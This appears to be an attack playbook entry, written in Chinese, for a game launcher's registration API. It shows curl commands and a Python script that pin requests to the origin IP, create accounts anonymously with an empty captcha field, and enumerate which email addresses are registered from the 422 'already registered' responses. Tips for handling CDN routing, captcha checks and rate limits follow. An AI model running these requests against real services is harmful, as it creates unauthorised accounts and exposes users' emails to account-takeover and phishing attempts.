# 启动器注册接口：无验证码开放注册 + 邮箱存在性 oracle

## 1. 前置条件
- 目标为「游戏启动器」后端，路由形如：
  - `POST /action/account/register`（JSON：`{"email","password","captcha"}`）
  - `POST /action/account/auth`（登录）
  - `GET  /action/get-ticket`（签发登录票据）
- 多区域 vhost 命名规律：`<region>-launcher-prod-01.<main-domain>`（如 cn- / ru-）。
- **DNS 常为泛解析**：必须先用 DoH/权威 DNS 取真实 A，再用 `curl --resolve <vhost>:443:<src_ip>` 钉死；
  python 侧 `requests(trust_env=False)`，避免 TUN/fake-IP 把请求打到 CDN 默认站。
- 无需账号、会话、验证码。

## 2. 先做对照（证明是绕过而不是正常开放）
1) 主站注册入口已关闭（`/signup` 提示关闭 / 提交被拒），登录与找回被 hCaptcha 拦住；
2) 启动器接口仍能匿名建号 ⇒ 注册面绕过成立。

## 3. 最小复现（curl）

```bash
IP=<启动器源站IP>; LH=<region>-launcher-prod-01.<main-domain>
EMAIL="probe_$(date +%s)@example.com"; PASS="<强口令:≥8位含大小写数字>"

# 3.1 新邮箱 → 注册成功
curl -sk -D - --noproxy '*' --resolve "$LH:443:$IP" \
  -H 'Content-Type: application/json' \
  --data-binary "{\"email\":\"$EMAIL\",\"password\":\"$PASS\",\"captcha\":\"\"}" \
  "https://$LH/action/account/register"
# 期望: HTTP/1.1 200 OK
#       [true,"Регистрация прошла успешно, подождите..."]

# 3.2 已知存在的邮箱 → 明确拒绝（oracle）
curl -sk -D - --noproxy '*' --resolve "$LH:443:$IP" \
  -H 'Content-Type: application/json' \
  --data-binary "{\"email\":\"admin@<main-domain>\",\"password\":\"$PASS\",\"captcha\":\"\"}" \
  "https://$LH/action/account/register"
# 期望: HTTP/1.1 422 Unprocessable Entity
#       [false,"Эта почта уже зарегистрирована"]
```

## 4. 批量邮箱枚举（python，串行 + 限速）

```python
import json, time, requests
BASE = "https://<launcher-host>"
# 泛解析环境下：--resolve 等价物
requests.packages.urllib3.disable_warnings()
S = requests.Session(); S.trust_env = False
HEAD = {"Content-Type": "application/json"}

def probe(email):
    r = S.post(BASE + "/action/account/register",
               json={"email": email, "password": "<StrongPass123>", "captcha": ""},
               headers=HEAD, verify=False, timeout=15)
    body = r.text
    if r.status_code == 200 and body.startswith("[true"):
        return "NEW"        # 未注册 → 已被真实建号，务必记账
    if "уже зарегистрирована" in body:
        return "EXISTS"     # 已注册
    return f"OTHER({r.status_code}):{body[:120]}"

for e in ["admin@<main-domain>", "support@<main-domain>"]:
    print(e, probe(e)); time.sleep(2)
```

## 5. 判据

| 现象 | 结论 |
|---|---|
| 200 + `[true,"Регистрация прошла успешно, подождите..."]` | 注册成功（新邮箱，已建号） |
| 422 + `[false,"Эта почта уже зарегистрирована"]` | 邮箱已存在 → 存在性 oracle |
| 422 + `[false,"Неверно введен Логин или Пароль"]`（登录接口） | 账号已建但**未激活**，注册未直接换会话 |
| 200/4xx + captcha 相关报错 | 该区域实例硬校验验证码，此打法不适用 |

## 6. 失败常见原因
- **泛解析/假 IP**：没 `--resolve` 打到 CDN 默认站，返回 200 但是别的页面。
- **captcha 硬校验**：不同区域部署配置不一致（`simple_captcha=true`），空串会被拒。
- **邮箱域黑名单**：一次性邮箱域常被拒，用 example.com 等保留测试域更稳。
- **限流/封禁**：批量枚举前先测 3~5 发间隔 2s 是否稳定；被 429 就降速而非换 IP。
- **注册成功≠可用**：多数实现在登录/敏感动作处要求邮箱激活，见配套条目「get-ticket → /auth/{token} 换受信会话」。